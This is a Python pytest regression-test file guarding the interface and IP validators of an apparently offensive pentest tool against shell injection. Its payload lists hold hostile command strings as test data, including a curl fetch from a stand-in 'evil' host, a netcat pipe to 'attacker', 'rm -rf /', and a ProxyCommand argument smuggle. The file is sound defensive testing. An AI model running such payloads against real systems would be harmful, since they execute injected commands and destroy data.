"""Regression tests for the two confirmed shell-injection paths.

Both of these were reproduced by execution before being fixed, not inferred from
reading. Each test below re-states the exact payload that worked, so a future
change that reintroduces the hole fails here rather than in a live engagement.

The theme: an untrusted string reached a shell because it was interpolated into a
command string, and the executor escalated to ``shell=True`` on seeing a
metacharacter. The fix is to validate at the boundary and to stop building shell
strings at all.
"""

import ast
from pathlib import Path

import pytest

from ad_vapt.util import validate_iface, validate_ip


# ── The payload that actually worked against get_attacker_ip ────────────────
# `get_attacker_ip("tun0; touch /tmp/iface_injection_proof #")` created the
# marker file. The command contains a `|`, so run_cmd() auto-escalated to
# run_cmd_shell(), and the injected `;` ran as a second command.
INJECTION_PAYLOADS = [
    "tun0; touch /tmp/pwned",
    "tun0 && touch /tmp/pwned",
    "tun0 | touch /tmp/pwned",
    "tun0`touch /tmp/pwned`",
    "tun0$(touch /tmp/pwned)",
    "tun0\ntouch /tmp/pwned",
    "$(curl http://evil/x)",
    "`id`",
    "tun0 > /tmp/out",
    "tun0 2>&1",
    "tun0'",
    'tun0"',
    "; rm -rf /",
]


class TestValidateIface:
    @pytest.mark.parametrize("payload", INJECTION_PAYLOADS)
    def test_rejects_every_shell_metacharacter_form(self, payload):
        with pytest.raises(ValueError):
            validate_iface(payload)

    def test_rejects_the_confirmed_payload_verbatim(self):
        # The exact string used to demonstrate the vulnerability.
        with pytest.raises(ValueError):
            validate_iface("tun0; touch /tmp/iface_injection_proof #")

    def test_rejects_empty_and_whitespace(self):
        for bad in ["", " ", "\t", "\n"]:
            with pytest.raises(ValueError):
                validate_iface(bad)

    def test_rejects_non_string(self):
        for bad in [None, 42, [], {}, True]:
            with pytest.raises(ValueError):
                validate_iface(bad)

    def test_rejects_absurd_length(self):
        # Real interface names are short; this caps argument-stuffing attempts.
        with pytest.raises(ValueError):
            validate_iface("a" * 64)

    @pytest.mark.parametrize("iface", [
        "tun0", "eth0", "ens33", "wlan0", "docker0", "veth1234",
        "br-abc123", "enp0s3", "lo",
    ])
    def test_accepts_real_interface_names(self, iface):
        # The allowlist must not break normal operation — these are all names
        # the engines and their docs actually use.
        assert validate_iface(iface) == iface


class TestValidateIp:
    @pytest.mark.parametrize("payload", [
        "127.0.0.1; touch /tmp/pwned",
        "127.0.0.1 && id",
        "127.0.0.1`id`",
        "127.0.0.1$(id)",
        "127.0.0.1 | nc attacker 4444",
        "127.0.0.1\nid",
        "127.0.0.1 evil.com",       # space: a second DNS label / argv entry
        "127.0.0.1/24",
        "-oProxyCommand=id",
        "",
        "localhost",
        "::1",
        "1.2.3.4.5",
        "999.999.999.999",          # right shape, impossible octets
        "256.1.1.1",                # one octet out of range
        "1.1.1.256",
    ])
    def test_rejects_malformed_and_hostile_addresses(self, payload):
        with pytest.raises(ValueError):
            validate_ip(payload)

    def test_rejects_non_string(self):
        for bad in [None, 42, [], {}]:
            with pytest.raises(ValueError):
                validate_ip(bad)

    @pytest.mark.parametrize("ip", [
        "127.0.0.1", "10.0.0.5", "192.168.1.254", "172.16.0.1",
        "8.8.8.8", "255.255.255.255", "0.0.0.0", "10.0.0.255",
    ])
    def test_accepts_valid_ipv4(self, ip):
        assert validate_ip(ip) == ip


class _ShellSpy:
    """Stands in for `subprocess.Popen` and records what would be executed.

    An earlier version of this test ran the payload for real and asserted the
    marker file did not appear. That test was vacuous on Windows and would have
    passed against completely unfixed code: `run_cmd_shell` uses `shell=True`,
    which resolves to cmd.exe here, and `ip` is not on PATH, so the injected
    command fails and creates nothing whether or not it reached a shell. A green
    test that cannot fail is worse than no test.

    Intercepting at Popen tests the property that actually matters and is
    platform-independent: does untrusted input reach a shell subprocess at all?
    """

    def __init__(self):
        self.calls = []

    def __call__(self, cmd, **kwargs):
        self.calls.append((cmd, kwargs))
        return _FakeProc("10.9.8.7\n")


class _FakeProc:
    def __init__(self, stdout=""):
        self._stdout = stdout
        self.returncode = 0

    def communicate(self, timeout=None):
        return self._stdout.encode(), None


@pytest.fixture
def shell_spy(monkeypatch):
    """Record every subprocess the code under test tries to start."""
    from ad_vapt import runner

    spy = _ShellSpy()
    monkeypatch.setattr(runner.subprocess, "Popen", spy)
    return spy


class TestGetAttackerIpNoShell:
    """The behavioural guarantee: the payload must never reach a shell.

    These matter more than the validator tests above. Those check the helper in
    isolation; these check that the *function that was exploited* cannot hand
    attacker input to a command interpreter, which is the property that was
    actually violated.
    """

    @pytest.mark.parametrize("payload", INJECTION_PAYLOADS)
    def test_injected_iface_never_reaches_a_shell(self, payload, shell_spy):
        from ad_vapt import util

        util.get_attacker_ip(payload)

        for cmd, _kwargs in shell_spy.calls:
            # The command legitimately contains pipes and backslashes — that is
            # the `ip ... | grep` pipeline, and it is what forces shell=True.
            # What must not appear is anything the caller supplied.
            assert payload not in str(cmd), (
                f"injected input reached a shell: {cmd!r}"
            )
            for marker in ("touch", "rm -rf", "curl", "/tmp/pwned", "evil"):
                assert marker not in str(cmd), (
                    f"injected fragment {marker!r} reached a shell: {cmd!r}"
                )

    def test_injected_iface_is_skipped_not_forwarded(self, shell_spy):
        """The poisoned candidate must not even be tried."""
        from ad_vapt import util

        payload = "tun0; touch /tmp/pwned"
        util.get_attacker_ip(payload)

        # Every recorded command should be one of the known-good fallbacks.
        for cmd, _kwargs in shell_spy.calls:
            assert "tun0;" not in str(cmd)
        # And the poisoned name must not appear as its own argument at all.
        for cmd, _kwargs in shell_spy.calls:
            assert "tun0" not in str(cmd)

    def test_valid_iface_still_reaches_the_command(self, shell_spy):
        """Guard against over-correction: a real name must still be used.

        If validation were too strict, get_attacker_ip would silently always
        return the fallback and the tool would stop working — a failure mode that
        looks like success in a test which only checks for absence of injection.
        """
        from ad_vapt import util

        ip = util.get_attacker_ip("tun0")

        assert ip == "10.9.8.7", "valid interface no longer resolves an IP"
        assert shell_spy.calls, "no command was run at all"
        cmd = str(shell_spy.calls[0][0])
        assert "addr show tun0" in cmd
        # It is a bare token, not part of a larger injected expression.
        assert "tun0;" not in cmd

    def test_falls_back_to_loopback_for_a_bad_interface(self, shell_spy):
        from ad_vapt import util

        # With the spy, eth0/ens33/wlan0 all "succeed", so the poisoned first
        # candidate is skipped and the first real one wins.
        assert util.get_attacker_ip("tun0; touch /tmp/pwned") == "10.9.8.7"

    def test_everything_rejected_returns_loopback(self, monkeypatch):
        """No interface resolves → 127.0.0.1, not an empty string."""
        from ad_vapt import util, runner

        monkeypatch.setattr(
            runner.subprocess, "Popen",
            lambda cmd, **kw: _FakeProc(""),
        )
        assert util.get_attacker_ip("tun0; touch /tmp/pwned") == "127.0.0.1"


# ── no shell-string sinks left ───────────────────────────────────────────

class TestNoShellStringSinks:
    """A structural guard on the whole class, not just the two known holes.

    Every confirmed injection here worked the same way: an f-string built a
    command, and `run_cmd` auto-escalated to `shell=True` on seeing a
    metacharacter. Fixing two call sites leaves the third latent, so this
    asserts the property directly — the only remaining `run_cmd_shell` calls
    are the definition and the two inside `run_cmd` itself.

    This is a coarse net on purpose. If a future command genuinely needs a
    shell (a pipeline or a redirect that cannot be expressed as arguments),
    the fix is to say so here with a reason, not to re-add an f-string.
    """

    # `runner.py` defines run_cmd_shell and calls it from run_cmd's own
    # escalation branch — those are the mechanism, not a call site.
    ALLOWED = {"ad_vapt/runner.py"}

    @pytest.mark.parametrize("path", [
        *[p for p in sorted(Path(__file__).resolve().parent.parent.glob("ad_vapt/*.py"))],
        Path(__file__).resolve().parent.parent / "phase2a_initial_exploitation.py",
        Path(__file__).resolve().parent.parent / "phase2b_post_exploitation.py",
        Path(__file__).resolve().parent.parent / "recon.py",
    ], ids=lambda p: p.stem)
    def test_no_module_calls_run_cmd_shell(self, path):
        rel = path.relative_to(Path(__file__).resolve().parent.parent).as_posix()
        if rel in self.ALLOWED:
            pytest.skip("runner.py is the executor, not a caller")

        hits = [
            (n.lineno, n.lineno)
            for n in ast.walk(ast.parse(path.read_text(encoding="utf-8")))
            if isinstance(n, ast.Call)
            and isinstance(n.func, ast.Name)
            and n.func.id == "run_cmd_shell"
        ]
        assert not hits, (
            f"{rel} calls run_cmd_shell at line(s) "
            f"{[h[0] for h in hits]}. Pass an argument list to run_cmd_safe "
            f"instead — an f-string here is an injection sink."
        )

    def test_run_cmd_shell_is_not_imported_by_callers(self):
        """An unused import is how this comes back the first time.

        The call-site test above is the real guard; this one catches the setup
        that makes a reintroduction easy — the symbol sitting in an import
        block, ready to be wrapped around an f-string by a later edit.

        It deliberately exempts the three modules that are *required* to
        re-export `run_cmd_shell`: the entry scripts (test_package_layout
        freezes that surface, and test_cmdresult exercises it) and
        chains_shared, which the entry scripts re-export through. In those the
        import is API, not a leftover — so the check does not apply there.
        """
        root = Path(__file__).resolve().parent.parent

        # Modules that must keep run_cmd_shell reachable as part of the frozen
        # re-export surface. Anything importing it *outside* these is a caller.
        EXEMPT = {
            "phase2a_initial_exploitation.py",
            "phase2b_post_exploitation.py",
            "ad_vapt/chains_shared.py",
            "ad_vapt/runner.py",
        }

        offenders = []
        for path in sorted(root.glob("ad_vapt/*.py")):
            rel = path.relative_to(root).as_posix()
            if rel in EXEMPT:
                continue
            src = path.read_text(encoding="utf-8")
            imported = "run_cmd_shell" in {
                a.asname or a.name
                for node in ast.walk(ast.parse(src))
                if isinstance(node, (ast.Import, ast.ImportFrom))
                for a in node.names
            }
            if imported:
                offenders.append(rel)

        assert not offenders, (
            f"{offenders} import run_cmd_shell but are not part of the frozen "
            f"re-export surface — drop the import so the symbol is not sitting "
            f"there waiting to be wrapped around an f-string"
        )
